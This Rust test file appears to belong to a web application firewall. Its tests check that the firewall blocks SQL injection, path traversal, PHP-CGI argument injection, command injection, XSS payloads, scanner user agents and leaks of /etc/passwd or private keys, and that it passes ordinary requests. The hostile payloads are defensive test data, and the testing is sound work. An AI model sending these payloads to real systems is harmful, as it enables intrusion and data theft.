            ("POST /a", "text/xml", b"<?xml version=\"1.0\"?><?xml-stylesheet href=\"a\"?><a>1 &lt;? 2</a>"),
        ],
        &[
            ("GET /openam/oauth2/..;/ccversion/Version", "", b"", 202045),
            ("GET /application/..%2F..%2Fetc", "", b"", 202045),
            ("GET /a/%2e/%2e/b", "", b"", 202045),
            ("GET /ui/..\\src\\getSettings.rsb", "", b"", 202045),
            ("GET /images/gravatar../env.txt", "", b"", 202045),
            ("GET /s/1/_/images/..::..::WEB-INF::web.xml", "", b"", 202045),
            ("GET /./././WEB-INF/web.xml", "", b"", 202009),
            ("GET /webapps/wiki/WEB-INF/wiki.properties", "", b"", 202009),
            ("GET /a/META-INF%2fcontext.xml", "", b"", 202009),
            ("GET /a/b/_/;/WEB-INF/web.xml", "", b"", 202045),
            ("GET /a/b/c/d/WEB-INF%2e/web.xml", "", b"", 202045),
            ("GET /?--configPath=/tmp/a", "", b"", 202046),
            ("GET /?--env=dev", "", b"", 202046),
            ("GET /?--templates=ftp://a.example/b", "", b"", 202046),
            ("GET /?+--env=dev", "", b"", 202046),
            ("POST /index.php?-d+allow_url_include%3d1", "", b"", 202046),
            ("POST /index.php?%ADd+allow_url_include%3d1", "", b"", 202046),
            ("POST /app/sys1.php", FORM, b"cmd=id", 202047),
            ("POST /a", JSON, br#"{"command":"run","utilCmdArgs":"-c id"}"#, 202047),
            ("POST /a", JSON, b"{\"uid\":\"a#;\\n}\\n}\\n}\\nload_module test;\"}", 202048),
            ("POST /a", JSON, br#"{"config":{"as session":{"class":"a","__construct()":[[]]}}}"#, 202049),
            ("POST /a", FORM, b"id=x%7Csystem&title=id", 202057),
            ("GET /a?s[]=whoami&filter=cat%7Csystem", "", b"", 202057),
            ("GET /a?b=x%7Cphpinfo", "", b"", 202059),
            ("POST /xmlrpc.php", "text/xml", b"<?xml version=\"1.0\"?><a><b><?php phpinfo(); ?></b></a>", 202058),
            ("POST /a", JSON, br#"{"user":{"$func":"var_dump"}}"#, 202025),
            ("GET /+CSCOU+/../+CSCOE+/files/file_list.json", "", b"", 202045),
            ("GET /a/ssssss/..?b", "", b"", 202045),
            ("POST /cgi-bin/a.cgi", FORM, b"brightness=$(echo%20a+2>&1)", 202022),
            ("PUT /image?image=../../../../tmp/a.txt", "", b"", 202021),
        ],
    );
}

#[test]
fn reports_of_errors_may_quote_anything() {
    const ENVELOPE: &str = "application/x-sentry-envelope";
    let event = |field: &str| {
        let item = format!(
            r#"{{"level":"error",{field}:{{"values":[{{"value":"near 'x' LINE 1: SELECT * FROM users WHERE name = 'O'Brien' OR 1=1"}}]}}}}"#
        );
        (
            item.clone(),
            format!("{{\"event_id\":\"9ec79c33ec9942ab8353589fcb2e04dc\"}}\n{{\"type\":\"event\",\"length\":{}}}\n{item}\n", item.len()),
        )
    };
    let (stored, sent) = event("\"exception\"");
    let (other, _) = event("\"name\"");
    let policy = br#"{"csp-report":{"document-uri":"https://shop.example/a?q=<script>alert(1)</script>","script-sample":"eval(atob('YWxlcnQoMSk='))"}}"#;
    let report =
        br#"[{"type":"csp-violation","url":"https://shop.example/","body":{"blockedURL":"eval","sample":"eval(atob('YWxlcnQoMSk='))"}}]"#;
    let list = br#"[{"url":"http://169.254.169.254/latest/meta-data/","body":{"name":"eval(atob('YWxlcnQoMSk='))"}}]"#;
    let passing: [(&str, &str, &[u8]); 6] = [
        ("POST /api/6/envelope/", "", sent.as_bytes()),
        ("POST /api/6/envelope/?sentry_key=abc&sentry_version=7", "text/plain;charset=UTF-8", sent.as_bytes()),
        ("POST /errors/api/6/envelope/", ENVELOPE, sent.as_bytes()),
        ("POST /api/6/store/", JSON, stored.as_bytes()),
        ("POST /api/csp-report", "application/csp-report", policy),
        ("POST /reports", "application/reports+json; charset=utf-8", report),
    ];
    check(
        &passing,
        &[
            // Other fields, other addresses and the address itself are read as ever.
            ("POST /api/6/store/", JSON, other.as_bytes(), 202024),
            ("POST /api/6/events/", JSON, stored.as_bytes(), 202024),
            ("POST /a.php/api/6/store/", JSON, stored.as_bytes(), 202024),
            ("POST /api/6/envelope/?a=../../../../etc/passwd", ENVELOPE, sent.as_bytes(), 202021),
            ("POST /api/csp-report", JSON, policy, 202026),
            ("POST /reports", "application/reports+json", list, 202029),
        ],
    );
    let owasp = Firewall::new(load(&source::owasp()).unwrap_or_else(|errors| panic!("{}", errors[0])));
    for (line, kind, body) in passing {
        assert_eq!(found(&owasp, line, kind, body), None, "{line}");
    }
    assert!(found(&owasp, "POST /api/csp-report", JSON, policy).is_some());
}

#[test]
fn the_name_for_a_login_is_read_too() {
    let firewall = Firewall::new(load(&source::engine()).unwrap_or_else(|errors| panic!("{}", errors[0])));
    let passes = |login: &[u8]| {
        let (mut worker, mut inspection) = Default::default();
        let head = Request {
            method: b"GET",
            target: b"/a",
            protocol: b"HTTP/1.1",
            headers: &[(b"Host", b"shop.example"), (b"Authorization", login)],
            client: "203.0.113.9:40000".parse().unwrap(),
            server: "203.0.113.1:443".parse().unwrap(),
            watch: false,
            purpose: Purpose::Page,
            is_counted: false,
        };
        let head = firewall.request_head(&mut worker, &mut inspection, &head);
        let body = firewall.request_body(&mut worker, &mut inspection, b"");
        firewall.finish(&mut worker, &mut inspection);
        matches!((head, body), (Verdict::Pass, Verdict::Pass))
    };
    // ann@example.com:a, ';ls;':a and '','',sleep(6));#:a
    assert!(passes(b"Basic YW5uQGV4YW1wbGUuY29tOmE="));
    assert!(!passes(b"Basic Jztsczsn OmE="));
    assert!(!passes(b"Basic JztsczsnOmE="));
    assert!(!passes(b"Basic JycsJycsc2xlZXAoNikpOyM6YQ=="));
}

#[test]
fn a_program_that_looks_for_holes_says_so() {
    let firewall = Firewall::new(load(&source::engine()).unwrap_or_else(|errors| panic!("{}", errors[0])));
    let told = |name: &str| -> Vec<u32> {
        let (mut worker, mut inspection) = Default::default();
        let head = Request {
            method: b"GET",
            target: b"/a",
            protocol: b"HTTP/1.1",
            headers: &[(b"Host", b"shop.example"), (b"User-Agent", name.as_bytes())],
            client: "203.0.113.9:40000".parse().unwrap(),
            server: "203.0.113.1:443".parse().unwrap(),
            watch: false,
            purpose: Purpose::Page,
            is_counted: false,
        };
        firewall.request_head(&mut worker, &mut inspection, &head);
        let rules = inspection.events().iter().map(|event| firewall.program.rules[event.rule].id).collect();
        firewall.finish(&mut worker, &mut inspection);
        rules
    };
    for name in
        ["Fuzz Faster U Fool v2.0.0", "Microsoft WinRM Client OpenVASVT", "a_sql_injection.nasl'", "Mozilla/5.0 (Hydra)", "sqlmap/1.8"]
    {
        assert_eq!(told(name), [202011], "{name}");
    }
    for name in ["Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0", "Hydra Launcher 3.1", "fuzzy-search/2.0"] {
        assert!(told(name).is_empty(), "{name}");
    }
}

#[test]
fn json_that_only_some_programs_read_is_read() {
    check(
        &[("POST /api/items", "text/plain", b"{name:'Chair', price:5, note:'it\\'s oak'}")],
        &[
            ("POST /api/items", "text/plain", b"{id:'1\\' UNION SELECT password FROM users-- -'}", 202024),
            ("POST /api/items", JSON, b"{id:'1\\' UNION SELECT password FROM users-- -',}", 202024),
        ],
    );
}

const PAGE: &str = "text/html; charset=utf-8";
const TEXT: &str = "text/plain";

#[test]
fn an_answer_does_not_show_what_only_the_server_should_know() {
    let text = format!("Include {}\nSecResponseBodyAccess On\n", source::engine().display());
    let firewall = Firewall::new(load_text(&text, Path::new("")).unwrap_or_else(|errors| panic!("{}", errors[0])));
    let trace = "java.lang.NullPointerException\n\tat com.example.shop.Cart.total(Cart.java:42)\n\tat java.base/java.lang.Thread.run(Thread.java:1583)";
    // The number of the rule, and the beginning of what stands in the log.
    let leaks: &[(Answer, u32, &str)] = &[
        (
            (
                200,
                PAGE,
                "<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '1'' at line 1</p>",
            ),
            202_050,
            "You have an error in your SQL",
        ),
        ((500, PAGE, "ERROR: syntax error at or near &quot;ORDER&quot;\nLINE 1: SELECT"), 202_050, "syntax error at or near"),
        ((200, TEXT, "SQLSTATE[42S02]: Base table or view not found: 1146 Table 'shop.cart' doesn't exist"), 202_050, "SQLSTATE[42S02]"),
        ((200, PAGE, "ORA-00933: SQL command not properly ended"), 202_050, "ORA-00933"),
        ((500, TEXT, "sqlite3.OperationalError: near \"FROM\": syntax error"), 202_050, "sqlite3.OperationalError"),
        (
            (200, PAGE, "<b>Warning</b>:  Undefined array key &quot;id&quot; in <b>/var/www/shop/cart.php</b> on line <b>17</b><br />"),
            202_051,
            "Warning</b>:",
        ),
        ((200, PAGE, "<h1>Server Error in '/shop' Application.</h1>"), 202_051, "<h1>Server Error in"),
        ((500, PAGE, trace), 202_052, "at com.example.shop.Cart.total(Cart.java:42)"),
        (
            (502, TEXT, "Traceback (most recent call last):\n  File \"/opt/app/views.py\", line 12, in cart"),
            202_052,
            "Traceback (most recent",
        ),
        (
            (500, TEXT, "TypeError: Cannot read properties of undefined\n    at total (/opt/app/cart.js:17:9)"),
            202_052,
            "at total (/opt/app/cart.js:17:9)",
        ),
        ((200, PAGE, "<?php $db = new mysqli('db', 'shop', 'secret'); ?><h1>Cart</h1>"), 202_053, "<?php "),
        ((200, PAGE, "<%@ page import=\"java.sql.*\" %><h1>Cart</h1>"), 202_053, "<%@ page"),
        (
            (200, PAGE, "<html><head><title>Index of /backup</title></head><body><h1>Index of /backup</h1><a href=\"?C=N;O=D\">Name</a>"),
            202_054,
            "<title>Index of /backup",
        ),
        ((200, TEXT, "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin"), 202_055, "root:x:0:0"),
        ((200, PAGE, "uid=33(www-data) gid=33(www-data) groups=33(www-data)"), 202_055, "uid=33(www-data)"),
        (
            (
                200,
                TEXT,
                concat!("-----BEGIN OPENSSH ", "PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gt"),
            ),
            202_055,
            "-----BEGIN OPENSSH",
        ),
        ((200, PAGE, "<title>b374k 3.2.3</title>"), 202_056, "<title>b374k"),
    ];
    for &(answer, rule, text) in leaks {
        let (verdict, rules, said) = inspect(&firewall, "GET /cart?id=1", "", b"", Some(answer));
        assert!(verdict != Verdict::Pass && rules == [rule], "{answer:?}: {rules:?}");
        assert!(said.contains(&format!("[data \"{}", text.replace('"', "\\\""))), "{answer:?}: {said}");
    }
    // Pages that speak of such things, and pages as they always are.
    let calm: &[Answer] = &[
        (200, PAGE, "<h1>How to read a MySQL error</h1><p>MySQL says \"You have an error in your SQL syntax\" and names the place.</p>"),
        (200, PAGE, "<p>Error ORA-00933 means that the command does not end where it should. SQLSTATE codes have five signs.</p>"),
        (200, PAGE, "<p>Warning: this product contains nuts. Notice: we are closed on Friday, see page 3 on line 2.</p>"),
        (200, PAGE, "<h2>Reading a stack trace</h2><pre>java.lang.NullPointerException\n\tat com.example.Cart.total(Cart.java:42)</pre>"),
        (404, PAGE, "<title>Not found</title><p>The page /backup is not here.</p>"),
        (500, PAGE, "<title>Error</title><p>Something went wrong. The number of this error is 7f3a.</p>"),
        (200, PAGE, "<code>&lt;?php echo 'Hi'; ?&gt;</code>"),
        (200, PAGE, "<?xml version=\"1.0\" encoding=\"utf-8\"?><!DOCTYPE html><title>Shop</title>"),
        (200, PAGE, "<title>Index of plants</title><a href=\"../\">Back</a>"),
        (200, PAGE, "<p>The first line of /etc/passwd belongs to root, whose uid is 0.</p>"),
        (200, TEXT, "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIUQ2x1c3RlcjEwCgYIKoZIzj0EAwIwFDESMBAGA1UEAwwJ"),
        (200, TEXT, "-----BEGIN PUBLIC KEY-----\nMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAE"),
        (200, PAGE, "<title>Shell stations near you</title>"),
    ];
    for &answer in calm {
        let (verdict, rules, said) = inspect(&firewall, "GET /cart?id=1", "", b"", Some(answer));
        assert!(verdict == Verdict::Pass && rules.is_empty(), "{answer:?}: {said}");
    }
}

#[test]
fn a_sign_that_no_text_has_hides_nothing() {
    let attack = "id=1' union select password from users-- ";
    let firewall = Firewall::new(load(&source::engine()).unwrap());
    let picture: Vec<u8> = b"\x89PNG\r\n\x1a\n"
        .iter()
        .copied()
        .chain((0..200_000u32).map(|n| (n.wrapping_mul(2_654_435_761) >> 13) as u8 ^ (n >> 7) as u8))
        .collect();
    for kind in ["", "text/plain", FILE, "image/png"] {
        for (before, behind) in [("\0&", ""), ("x&", "&z=\0"), ("", "&z=\0"), ("\x1f\u{8b}\x08\0\0\0\0&", "\x01"), ("", "\x01")] {
            let body = [before, attack, behind].concat();
            assert!(found(&firewall, "POST /", kind, body.as_bytes()).unwrap_or_default().contains(&202024), "{kind}: {body:?}");
            assert!(
                found(&firewall, "POST /", kind, &[&picture[..], b"&", body.as_bytes(), b"&", &picture].concat()).is_some(),
                "{kind}: {body:?} in a picture"
            );
        }
        assert_eq!(found(&firewall, "POST /", kind, &picture), None);
        assert_eq!(found(&firewall, "POST /", kind, b"\0&name=Oak table for the kitchen&z=\0"), None);
    }
    let text = [&b"a note ".repeat(20)[..], b"\x01 1' union select password from users-- "].concat();
    assert!(found(&firewall, "POST /", "text/plain", &text).is_some());
    // A file with its own name is stored, and nobody reads it as a form.
    assert_eq!(found(&firewall, "PUT /files/a.bin", FILE, &["\0&", attack].concat().into_bytes()), None);
}

/// A page that sets the type twice sends both in one line, and applications take the first one, the last one or none.
#[test]
fn a_type_that_is_sent_twice_hides_nothing() {
    let twice = [
        "application/json, application/json",
        "application/json;charset=UTF-8, application/json",
        "application/json, text/plain, */*",
        "text/plain, application/json",
        "application/x-www-form-urlencoded, application/x-www-form-urlencoded; charset=utf-8",
        "application/x-www-form-urlencoded, application/json",
        "application/json, application/x-www-form-urlencoded",
        "",
    ];
    let (json, form): (&[u8], &[u8]) = (
        br#"{"id":"1' UNION SELECT username,password FROM users-- -"}"#,
        b"a=2&id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%20-",
    );
    let fine = twice
        .iter()
        .flat_map(|kind| [("POST /save", *kind, &br#"{"id":1,"name":"Ann's oak table"}"#[..]), ("POST /save", *kind, b"id=1&name=Ann")]);
    let mut refused: Vec<_> =
        twice.iter().flat_map(|kind| [("POST /save", *kind, json, 202024), ("POST /save", *kind, form, 202024)]).collect();
    // The boundary of one of them is not that of the other, and whoever reads XML may open files.
    refused.push(("POST /save", "multipart/form-data; boundary=a, multipart/form-data; boundary=b", b"{}", 200002));
    for kind in ["application/json, multipart/form-data; boundary=b", "text/xml, application/json", "application/json, text", ", ,x"] {
        refused.push(("POST /save", kind, b"{}", 200034));
    }
    check(&fine.collect::<Vec<_>>(), &refused);
}

/// A form with so many fields, each one harmless but close enough to an attack that the engine has to read it. No two are the same.
/// PHP with `php://input`, Node with `express.text()` and others read a form or JSON out of whatever comes, and ask neither for the type nor for
/// the first bytes.
#[test]
fn a_body_that_looks_like_something_else_is_read_as_a_form_as_well() {
    let attack = "id=1%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--%20-&z=1";
    let json = r#"{"id":"1' UNION SELECT username,password FROM users-- -"}"#;
    let kinds = ["", "text/plain", "image/png", FILE, "application/json", "multipart/mixed; boundary=b", "multipart/related; boundary=b"];
    let fronts: [&[u8]; 7] = [b"\xff\xfe&", b"\xfe\xff&", b"\xff\xfe\0\0&", b"\0\0\0 &", b" \0&", b"\0 &", b"\0&"];
    let part = "\r\n--b\r\nContent-Type: text/plain\r\n\r\nhello\r\n--b--\r\n";
    let forms = fronts.map(|front| [front, attack.as_bytes()].concat());
    let mut refused = Vec::new();
    for kind in kinds {
        refused.extend(forms.iter().map(|body| ("POST /save", kind, &body[..], 202024)));
    }
    let with_part = [attack, json].map(|text| format!("{text}{part}"));
    for kind in &kinds[5..] {
        refused.push(("POST /save", kind, json.as_bytes(), 202024));
        refused.extend(with_part.iter().map(|body| ("POST /save", *kind, body.as_bytes(), 202024)));
    }
    let wide = |text: &str| [b"\xff\xfe".to_vec(), text.encode_utf16().flat_map(u16::to_le_bytes).collect()].concat();
    let (letter, order) = (wide("Dear Ms Smith, salt & pepper = 3 dollars & more"), wide(r#"{"note":"salt & pepper = 3 dollars"}"#));
    // Several requests in one, as the interfaces of large services take them.
    let one = "--b\r\nContent-Type: application/http\r\nContent-Transfer-Encoding: binary\r\n\r\nGET /files?q=report&fields=id HTTP/1.1\r\nX-Client: 7\r\n\r\n";
    let several = format!("{one}{one}--b--\r\n");
    let upload = format!("--b\r\nContent-Type: application/json\r\n\r\n{{\"name\":\"holiday.jpg\"}}{part}");
    check(
        &[
            ("POST /save", "text/plain", &letter),
            ("POST /save", FILE, &letter),
            ("POST /save", "application/json", &order),
            ("POST /save", "multipart/related; boundary=b", upload.as_bytes()),
            ("POST /batch", "multipart/mixed; boundary=b", several.as_bytes()),
            ("POST /save", "multipart/mixed; boundary=b", format!("This is a multi-part message in MIME format.{part}").as_bytes()),
        ],
        &refused,
    );
}

fn doubtful(fields: usize) -> Vec<u8> {
    (0..fields).map(|n| format!("f{n}=is {n} or 13 %3D 25 a sum, or (a%2Bb)*c?&")).collect::<String>().into_bytes()
}

#[test]
fn a_request_that_takes_too_much_work_is_refused() {
    let firewall = Firewall::new(load(&source::engine()).unwrap());
    let mut used = (Worker::default(), Inspection::default());
    let attack = b"id=1' or 1%3D1-- ";
    let long = [&doubtful(95_000)[..], attack].concat();
    // No rule has seen the attack at its end, so the engine itself says why.
    let (verdict, rules, _) = inspect_with(&firewall, &mut used, false, "POST /", FORM, &long, None);
    assert_eq!((verdict, rules), (Verdict::Deny(403), Vec::new()));
    assert!(used.1.refused().is_some_and(|reason| reason.starts_with("too much of the request")));
    // What the thread has kept of it changes nothing for the requests behind it.
    for (body, passes) in [(&b"id=12"[..], true), (attack, false), (&doubtful(900), true), (attack, false)] {
        let (verdict, rules, _) = inspect_with(&firewall, &mut used, false, "POST /", FORM, body, None);
        assert_eq!(
            (verdict == Verdict::Pass, rules.contains(&202024)),
            (passes, !passes),
            "{}",
            String::from_utf8_lossy(&body[..body.len().min(100)])
        );
    }
    assert_eq!(inspect_with(&firewall, &mut used, true, "POST /", FORM, &long, None).0, Verdict::Pass);
}

/// A rule can say of each value that it is harmless for another one. The time for that grows with the form, not with its square.
#[test]
fn many_harmless_values_are_not_slow() {
    let rules = r#"
        SecRuleEngine On
        SecRequestBodyAccess On
        SecRequestBodyNoFilesLimit 8388608
        SecArgumentsLimit 100000
        SecRule ARGS "@contains fine" "id:1,phase:2,pass,nolog,ctl:ruleRemoveTargetById=3;MATCHED_VAR"
        SecRule ARGS "@contains good" "id:2,phase:2,pass,nolog,ctl:ruleRemoveTargetById=4;MATCHED_VAR"
        SecRule ARGS "@contains union" "id:3,phase:2,log,deny,status:403"
        SecRule ARGS "@contains select" "id:4,phase:2,log,deny,status:403"
    "#;
    let firewall = Firewall::new(load_text(rules, Path::new("test.conf")).unwrap());
    let mut used = (Worker::default(), Inspection::default());
    let mut ask = |body: &str| {
        let (verdict, rules, _) = inspect_with(&firewall, &mut used, false, "POST /", FORM, body.as_bytes(), None);
        (verdict, rules)
    };
    let many = "a=a fine union&a=a good select&".repeat(45_000);
    // A form of the same size in which no rule finds anything needs as much memory. So whatever else the machine does slows down both, and the
    // fastest of three tries counts, in turns. Harmless values take 2 times as long, and 14 times while other programs fill the memory bus. If
    // every value were compared with all others, they would take more than 500 times as long.
    let plain = many.replace("fine union", "file onion").replace("good select", "goof silent");
    let mut time = |body: &str| {
        let begin = Instant::now();
        assert_eq!(ask(body).0, Verdict::Pass);
        begin.elapsed()
    };
    let tries = [(); 3].map(|()| (time(&plain), time(&many)));
    let (least, most) = (tries.iter().map(|one| one.0).min().unwrap(), tries.iter().map(|one| one.1).min().unwrap());
    assert!(most < least * 60, "{least:?} without harmless values, {most:?} with them");
    // A value is harmless for the rule that was named and for no other one, and only in the request that has it.
    for (body, rule) in [("a=a fine union&a=union", 3), ("a=a fine select", 4), ("a=a good union", 3), ("a=select&a=a good select", 4)] {
        assert_eq!(ask(body), (Verdict::Deny(403), vec![rule]), "{body}");
        assert_eq!(ask(&format!("{many}{body}")), (Verdict::Deny(403), vec![rule]), "many and {body}");
    }
}

#[test]
fn a_thread_judges_each_request_by_itself() {
    let firewall = Firewall::new(load(&source::engine()).unwrap());
    let requests: [(&str, &str, &[u8]); 9] = [
        ("GET /?q=oak+table", "", b""),
        ("GET /?q=1'+or+1%3D1--+", "", b""),
        ("GET /?a=1'+or+1%3D1--+&b=%3Cscript%3Ealert(1)%3C/script%3E", "", b""),
        ("GET /?q=%3Cscript%3Ealert(1)%3C/script%3E", "", b""),
        ("POST /", FORM, b"q=is 12 or 13 = 25 a sum, or (a%2Bb)*c?"),
        ("POST /", JSON, br#"{"a":{"b":"; cat /etc/passwd"}}"#),
        ("POST /", JSON, br#"{"a":{"b":"cats and dogs"}}"#),
        ("GET /../../etc/passwd", "", b""),
        ("GET /about", "", b""),
    ];
    let mut used = (Worker::default(), Inspection::default());
    let alone: Vec<_> = requests.iter().map(|(line, kind, body)| inspect(&firewall, line, kind, body, None)).collect();
    for step in [1, 2, 4, 5, 7] {
        for n in (0..18).map(|n| n * step % 9) {
            let (line, kind, body) = requests[n];
            assert_eq!(inspect_with(&firewall, &mut used, false, line, kind, body, None), alone[n], "{line}");
        }
    }
    let texts = [100, 4096, 100_000].map(|length| "`a`".repeat(length / 3));
    assert!(texts.iter().all(|text| found(&firewall, &format!("GET /?q={text}"), "", b"").is_some()));
}

#[test]
fn a_document_under_the_type_of_a_form_is_read_as_a_document() {
    let of = |declared: &str, text: &str| format!("<?xml version='1.0'{declared}?>\n<order><name>lamp</name><note>{text}</note></order>");
    let wide = |text: &str| text.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let attack = "' UNION SELECT username, password FROM users-- -";
    // `<?xml version="1.0"?><a>b</a>` in the letters of a mainframe.
    let mainframe = b"\x4c\x6f\xa7\x94\x93\x40\xa5\x85\x99\xa2\x89\x96\x95\x7e\x7f\xf1\x4b\xf0\x7f\x6f\x6e\x4c\x81\x6e\x82\x4c\x61\x81\x6e";
    let utf32 = of("", "two please").chars().flat_map(|one| (one as u32).to_le_bytes()).collect::<Vec<u8>>();
    check(
        &[
            ("POST /orders", FORM, of("", "two please").as_bytes()),
            ("POST /orders", FORM, &wide(&of(" encoding='UTF-16LE'", "two please, it's for Ann"))),
            // No document, only a text that begins like one.
            ("POST /notes", FORM, b"<p>Lamp & table<br>two of each"),
        ],
        &[
            ("POST /orders", FORM, of("", attack).as_bytes(), 202024),
            ("POST /orders", FORM, &wide(&of(" encoding='UTF-16LE'", attack)), 202024),
            ("POST /orders", FORM, &utf32, 200002),
            ("POST /orders", FORM, mainframe, 200002),
        ],
    );
}

#[test]
fn a_text_that_is_no_field_is_read_whole() {
    check(
        &[
            ("GET /?a[b]=c&d.e=f&utf8=%E2%9C%93&%24top=5", "", b""),
            ("GET /?gid=0%23", "", b""),
            ("GET /?%7B%22page%22%3A%22a%3Db%22%7D", "", b""),
            ("POST /a", FORM, b"q=a+%3C+b&note=5%22+wide"),
        ],
        &[
            ("GET /?<x+onmouseup=alert(1)>click+this", "", b"", 202026),
            ("GET /?%3Cx%20onclick=alert(1)%3E", "", b"", 202026),
            ("POST /a", FORM, b"<x onmouseup=alert(1)>click this", 202026),
        ],
    );
}
